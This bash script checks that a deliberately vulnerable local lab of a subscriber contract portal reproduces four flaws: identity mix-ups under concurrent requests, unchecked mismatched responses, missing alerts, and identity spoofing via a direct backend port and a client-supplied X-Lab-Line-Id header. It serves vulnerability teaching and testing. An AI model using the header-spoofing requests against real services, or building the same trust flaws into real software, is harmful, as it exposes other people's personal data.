#!/usr/bin/env bash
# 脆弱性のある構成（main）で、4つの層の問題が実際に起きることを確かめる。
# どれか1つでも再現しなければ終了コード 1 で止まる。
set -euo pipefail

if [[ ! -f docker-compose.yml ]]; then
  cd "$(dirname "$0")/.."
fi
PORT="${LAB_PORT:-23440}"
DIRECT_PORT="${LAB_DIRECT_PORT:-23441}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-line-portal-lab"

TMP_DIR="$(mktemp -d)"

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_line_portal -v ON_ERROR_STOP=1 -q -t -A -c "$1" </dev/null
}

restore_routes() {
  psql_q "UPDATE lab_line_routes r SET subscriber_id = s.subscriber_id FROM lab_subscribers s WHERE s.home_line_id = r.line_id AND r.subscriber_id <> s.subscriber_id;" >/dev/null 2>&1 || true
}
trap 'restore_routes; rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -sS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-line-portal-lab" and d.get("subscribers_seeded")==8 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

alerts_before="$(psql_q "SELECT count(*) FROM lab_proxy_alerts;")"

echo "=== [1] Identity layer: concurrent line-authenticated requests get another subscriber's data ==="
python3 - "$BASE_URL" <<'PY'
import json, sys, threading, urllib.error, urllib.request

base = sys.argv[1]
nums = [f"{i:04d}" for i in range(1, 9)]
results = []
lock = threading.Lock()

def one(n, barrier):
    barrier.wait()
    req = urllib.request.Request(f"{base}/api/me/contract", headers={"X-Lab-Sim-Key": f"sim-demo-{n}"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            st, body = r.status, r.read().decode("utf-8")
    except urllib.error.HTTPError as e:
        st, body = e.code, e.read().decode("utf-8")
    except Exception as e:
        st, body = -1, f"ERR {e}"
    with lock:
        results.append((n, st, body))

for _ in range(3):
    barrier = threading.Barrier(len(nums))
    ts = [threading.Thread(target=one, args=(n, barrier)) for n in nums]
    for t in ts:
        t.start()
    for t in ts:
        t.join()

if len(results) != 24:
    sys.exit(f"FAIL: expected 24 responses, got {len(results)}")
mixed = []
for n, st, body in results:
    if st != 200:
        sys.exit(f"FAIL: expected HTTP 200 for sim-demo-{n} on vulnerable main, got {st}: {body[:200]}")
    d = json.loads(body)
    if d.get("subject_line_id") != f"L-{n}" or d.get("msisdn") != f"090-0000-{n}":
        mixed.append((n, d.get("subject_line_id"), d.get("full_name")))
if not mixed:
    sys.exit("FAIL: no identity mix-up observed under concurrent requests (expected on vulnerable main)")
n, got, name = mixed[0]
print(f"REPRODUCED [1]: {len(mixed)}/24 concurrent requests received another subscriber's contract (e.g. sim-demo-{n} -> {got} '{name}').")
PY

echo "=== [2] Consistency layer: a response for another subscriber is delivered without checking ==="
moved="$(psql_q "UPDATE lab_line_routes SET subscriber_id = (SELECT subscriber_id FROM lab_subscribers WHERE home_line_id = 'L-0002') WHERE line_id = 'L-0001' RETURNING line_id;")"
if [[ "$moved" != "L-0001" ]]; then
  echo "FAIL: could not simulate a downstream mix-up (got '${moved}')" >&2
  exit 1
fi
code="$(curl -sS -o "$TMP_DIR/mixed.json" -w '%{http_code}' -m 10 -H "X-Lab-Sim-Key: sim-demo-0001" "${BASE_URL}/api/me/contract")"
restore_routes
python3 - "$code" "$TMP_DIR/mixed.json" <<'PY'
import json, pathlib, sys
code, path = sys.argv[1], sys.argv[2]
if code != "200":
    sys.exit(f"FAIL: expected HTTP 200 on vulnerable main, got {code}")
d = json.loads(pathlib.Path(path).read_text(encoding="utf-8"))
if d.get("subject_line_id") != "L-0002" or d.get("full_name") != "佐藤 花子":
    sys.exit(f"FAIL: expected the mismatched contract of L-0002 to be delivered, got {d.get('subject_line_id')}")
print("REPRODUCED [2]: request from line L-0001 received the contract of L-0002 ('佐藤 花子') and the proxy did not check request vs response.")
PY

echo "=== [3] Monitoring layer: the mix-ups above left no alert ==="
alerts_after="$(psql_q "SELECT count(*) FROM lab_proxy_alerts;")"
if [[ "$alerts_after" != "$alerts_before" ]]; then
  echo "FAIL: expected no new alerts on vulnerable main (before=${alerts_before}, after=${alerts_after})" >&2
  exit 1
fi
echo "REPRODUCED [3]: lab_proxy_alerts gained 0 rows after the mix-ups in [1] and [2]."

echo "=== [4] Path layer: direct backend port and client-supplied identity header ==="
direct_code="$(curl -sS -o "$TMP_DIR/direct.json" -w '%{http_code}' -m 5 -H "X-Lab-Line-Id: L-0003" "http://127.0.0.1:${DIRECT_PORT}/api/me/contract" || true)"
spoof_code="$(curl -sS -o "$TMP_DIR/spoof.json" -w '%{http_code}' -m 10 -H "X-Lab-Sim-Key: sim-demo-0001" -H "X-Lab-Line-Id: L-0004" "${BASE_URL}/api/me/contract")"
python3 - "$direct_code" "$TMP_DIR/direct.json" "$spoof_code" "$TMP_DIR/spoof.json" <<'PY'
import json, pathlib, sys
dcode, dpath, scode, spath = sys.argv[1:5]
if dcode != "200":
    sys.exit(f"FAIL: expected direct backend port to answer 200, got {dcode}")
d = json.loads(pathlib.Path(dpath).read_text(encoding="utf-8"))
if d.get("full_name") != "鈴木 一郎":
    sys.exit("FAIL: expected direct port to trust X-Lab-Line-Id: L-0003")
if scode != "200":
    sys.exit(f"FAIL: expected spoofed request via proxy to answer 200, got {scode}")
s = json.loads(pathlib.Path(spath).read_text(encoding="utf-8"))
if s.get("subject_line_id") != "L-0004" or s.get("full_name") != "高橋 美咲":
    sys.exit(f"FAIL: expected client-supplied X-Lab-Line-Id to override the proxy, got {s.get('subject_line_id')}")
print("REPRODUCED [4]: direct port returned '鈴木 一郎' for a hand-written header, and the proxy let the line L-0001 client read L-0004 ('高橋 美咲').")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
